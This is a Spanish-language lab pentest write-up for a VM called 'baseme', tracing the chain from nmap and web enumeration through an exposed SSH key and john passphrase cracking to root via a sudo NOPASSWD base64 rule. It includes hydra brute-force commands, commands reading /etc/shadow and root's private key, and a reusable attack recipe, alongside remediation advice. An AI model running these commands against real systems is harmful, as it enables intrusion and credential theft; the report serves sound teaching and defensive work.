> Versión saneada del informe original (HTML/PDF): sin IPs, flags, passphrase ni hashes.


# Informe de Pentest

  Máquina de laboratorio «baseme» — <IP>

    ROOT CONSEGUIDO
      Debian 10 (buster) · VirtualBox

    Fecha: 2026-11-12  ·  Atacante (Kali): <IP>  ·  Red: <IP>

    Flags: user.txt y root.txt obtenidas (valores omitidos)

## 1. Resumen ejecutivo

Se comprometió por completo la máquina <IP> (hostname baseme) partiendo de un escaneo sin credenciales hasta obtener acceso root. La cadena de ataque combinó tres debilidades: una ruta web oculta con nombre codificado en Base64 que exponía una clave SSH privada, una passphrase débil crackeable con las pistas de la propia web, y una regla sudo mal configurada (base64 con NOPASSWD) que permitió leer cualquier fichero como root.

Severidad | Debilidad | Impacto | 

CRÍTICA | Clave privada SSH expuesta en la web (ruta Base64 /aWRfcnNhCg==) | Acceso inicial al sistema como lucas | 

ALTA | Passphrase débil derivada de pistas públicas | Uso de la clave SSH robada | 

CRÍTICA | sudo NOPASSWD: /usr/bin/base64 | Lectura arbitraria como root → compromiso total | 

## 2. Objetivo y alcance

Campo | Valor | 

Dirección IP | <IP> | 

Hostname | baseme | 

SO / kernel | Debian GNU/Linux 10 (buster) · 4.19.0-9-amd64 | 

Servicios expuestos | 22/tcp OpenSSH 7.9p1 · 80/tcp nginx 1.14.2 | 

Usuarios con shell | root, lucas | 

## 3. Metodología y hallazgos (bitácora)

### Fase 1 — Descubrimiento de red

Comando | Hallazgo | 

nmap -sn <IP> | ✔ 5 hosts vivos; objetivo VirtualBox identificado | 

### Fase 2 — Escaneo de puertos y servicios

Comando | Hallazgo | 

nmap -p- --min-rate 2000 -T4 $IP | ✔ Solo 22 y 80 abiertos (65533 cerrados) | 

nmap -sV -sC -p22,80 -oA nmap_sc_131 $IP | ✔ OpenSSH 7.9p1 · nginx 1.14.2 · web sin título | 

### Fase 3 — Enumeración web (puerto 80)

Comando | Resultado | 

curl -s -i http://$IP/ | ✔ Base64 (mensaje de «lucas») + comentario con 6 frases | 

gobuster dir -w directory-list-2.3-medium -x php,txt,html,bak,zip | ✘ Solo index.html | 

feroxbuster -w raft-medium-words -d 2 | ✘ Solo / e index.html | 

curl -X OPTIONS / -X PUT · vhosts · http-enum | ✘ Sin WebDAV, sin vhosts, sin RCE web | 

curl http://$IP/aWRfcnNhCg== | ✔✔ Ruta = «id_rsa\n» en Base64 → clave privada SSH | 

Clave del reto: printf 'id_rsa\n' | base64 = aWRfcnNhCg==. Probar id_rsa sin el salto de línea (aWRfcnNh) devolvía 404; el nombre real incluía \n.

### Fase 4 — Acceso inicial (credenciales / SSH)

Comando | Resultado | 

hydra -l lucas -P <frases+base64> ssh://$IP | ✘ 0 válidas | 

hydra -L {lucas,root,frases} -P <frases+b64> | ✘ 0 válidas (96 combos) | 

hydra mutaciones / -C creds.txt / rockyou(300k) | ✘ 0 válidas (descartado tras hallar la clave) | 

ssh -i <claves de boxes previos> | ✘ Permission denied | 

curl http://$IP/aWRfcnNhCg== | base64 -d > ssh_key_131 | ✔ Clave de lucas descargada | 

ssh2john ssh_key_131 > hash_131.txt | ✔ Hash de passphrase extraído | 

john --wordlist=pass_b64.txt hash_131.txt | ✔ passphrase recuperada (una de las pistas en Base64) | 

ssh -i ssh_key_131 lucas@$IP | ✔✔ Shell como lucas (uid 1000) | 

cat ~/user.txt | 🏴 user.txt obtenida | 

### Fase 5 — Escalada de privilegios a root

Comando | Resultado | 

sudo -l | ✔ (ALL) NOPASSWD: /usr/bin/base64 ← GTFOBins | 

find / -perm -4000 -type f · getcap -r / · cat /etc/crontab | SUID estándar, sin caps, sin cron custom | 

sudo base64 /root/root.txt | base64 -d | 🏴 root.txt obtenida | 

sudo base64 /etc/shadow | base64 -d | ✔ Hashes de root y lucas | 

sudo base64 /root/.ssh/id_rsa | base64 -d > root_key_131 | ✔ Clave privada de root | 

ssh -i root_key_131 root@$IP | ✔✔✔ uid=0(root) — shell estable | 

GTFOBins — sudo base64: cualquier binario de lectura con sudo NOPASSWD permite exfiltrar ficheros protegidos. Con base64: sudo base64 /fichero | base64 -d revela su contenido como root.

## 4. Significado de las flags (opciones) usadas

Herramienta | Flag | Significado | 

nmap | -sn | Solo descubre hosts vivos (sin escanear puertos) | 

-p- | Los 65535 puertos | 

-sV / -sC | Versión del servicio / scripts por defecto | 

--min-rate / -T4 | Velocidad de envío / plantilla agresiva | 

-oA | Guarda en 3 formatos | 

hydra | -l / -L | Un login / lista de logins | 

-p / -P / -C | Una pass / diccionario / pares user:pass | 

-t / -f | Hilos / parar al primer acierto | 

-V / -o | Verbose / guardar aciertos | 

gobuster/ferox | -w / -x | Wordlist / extensiones | 

-d | Profundidad de recursión (ferox) | 

ssh/john | ssh -i | Autenticar con clave privada | 

john --wordlist | Crackear hash con diccionario | 

## 5. Receta reutilizable (otra IP)

Cambia solo la variable IP y reutiliza todo:

IP=<IP>          # <- nuevo objetivo

nmap -sn <IP>
nmap -p- --min-rate 2000 -T4 $IP
nmap -sV -sC -p<abiertos> -oA nmap_$IP $IP

curl -s -i http://$IP/                 # leer, decodificar base64, ver comentarios
gobuster dir -u http://$IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html
# probar palabras-pista como rutas codificadas (con y sin \n):
for w in palabra1 palabra2; do
  curl -s -o /dev/null -w "%{http_code} %s\n" "http://$IP/$(printf '%s\n' "$w" | base64)"
done

# clave SSH con passphrase:
curl -s "http://$IP/<ruta_b64>" | base64 -d > ssh_key
ssh2john ssh_key > hash.txt
john --wordlist=pass.txt hash.txt && john --show hash.txt
chmod 600 ssh_key && ssh -i ssh_key USUARIO@$IP

# escalada:
sudo -l; find / -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null
sudo base64 /root/root.txt | base64 -d      # si base64 NOPASSWD

## 6. Recomendaciones de remediación

- No publicar claves privadas en el servidor web, aunque sea tras una ruta "oculta" u ofuscada (la ofuscación no es seguridad).

- Passphrases robustas y no derivadas de pistas presentes en el propio sitio.

- Revisar sudoers: eliminar NOPASSWD sobre binarios que permiten lectura/escritura arbitraria (base64, cat, cp, etc.). Principio de mínimo privilegio.

- Rotar las claves SSH de lucas y root y las contraseñas, ya comprometidas.

- Actualizar nginx/OpenSSH a versiones soportadas.

## Apéndice — Hashes capturados

Se obtuvieron los hashes de root y del usuario desde /etc/shadow (omitidos en esta copia).

Informe generado el 2026-11-12 · Ejercicio de laboratorio autorizado (VM propia) · Uso educativo.
